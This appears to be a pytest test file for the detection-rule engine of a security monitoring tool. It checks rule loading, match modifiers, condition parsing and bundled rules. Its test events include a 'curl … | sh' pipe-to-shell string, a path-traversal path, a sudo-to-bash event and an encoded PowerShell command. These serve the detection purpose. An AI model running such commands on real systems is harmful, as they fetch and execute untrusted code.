import pytest

from sentinel.config import BASE_DIR
from sentinel.detection.rules import RuleError, load_rule, load_rules


def rule(detection, **kw):
    return load_rule({"id": "T-1", "title": "t", "severity": "low", "detection": detection, **kw})


def test_all_bundled_rules_load():
    rules = load_rules(BASE_DIR / "rules")
    assert len(rules) >= 15
    assert all(r.severity in {"low", "medium", "high", "critical"} for r in rules)


def test_list_is_or_and_fields_are_and():
    r = rule({"sel": {"action": "login_success", "user": ["root", "admin"]}, "condition": "sel"})
    assert r.matches({"action": "login_success", "user": "admin"})
    assert not r.matches({"action": "login_failed", "user": "admin"})
    assert not r.matches({"action": "login_success", "user": "ana"})


def test_modifiers():
    r = rule({"sel": {"extra.path|contains": "../", "extra.status|gte": 200,
                      "src_ip|cidr": "203.0.113.0/24"}, "condition": "sel"})
    assert r.matches({"src_ip": "203.0.113.5", "extra": {"path": "/a/../../etc", "status": 200}})
    assert not r.matches({"src_ip": "10.0.0.1", "extra": {"path": "/a/../../etc", "status": 200}})


def test_all_modifier():
    r = rule({"sel": {"message|contains|all": ["curl", "| sh"]}, "condition": "sel"})
    assert r.matches({"message": "curl http://x | sh"})
    assert not r.matches({"message": "curl http://x"})


def test_condition_with_not_and_parentheses():
    r = rule({"a": {"user": "root"}, "b": {"host": "web"}, "c": {"src_ip": "10.0.0.1"},
              "condition": "a and not (b or c)"})
    assert r.matches({"user": "root", "host": "db", "src_ip": "1.1.1.1"})
    assert not r.matches({"user": "root", "host": "web", "src_ip": "1.1.1.1"})


def test_list_field_matches_any_element():
    r = rule({"sel": {"extra.groups": "syscheck"}, "condition": "sel"})
    assert r.matches({"extra": {"groups": ["ossec", "syscheck"]}})


@pytest.mark.parametrize("condition", ["a and", "a or b", "(a", "a b"])
def test_invalid_condition(condition):
    with pytest.raises(RuleError):
        rule({"a": {"user": "x"}, "condition": condition})


def test_sudo_shell_rule_ignores_ssh_client():
    rules = {r.id: r for r in load_rules(BASE_DIR / "rules")}
    shell = rules["LNX-004"]
    assert shell.matches({"action": "sudo", "user": "ana", "extra": {"command": "/bin/bash"}})
    assert not shell.matches({"action": "sudo", "user": "ana", "extra": {"command": "/usr/bin/ssh"}})
    assert not shell.matches({"action": "sudo", "user": "ansible", "extra": {"command": "/bin/sh"}})


def test_encoded_powershell():
    rules = {r.id: r for r in load_rules(BASE_DIR / "rules")}
    ev = {"process": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
          "extra": {"command": "powershell.exe -nop -enc SQBFAFgA"}}
    assert rules["WIN-004"].matches(ev)
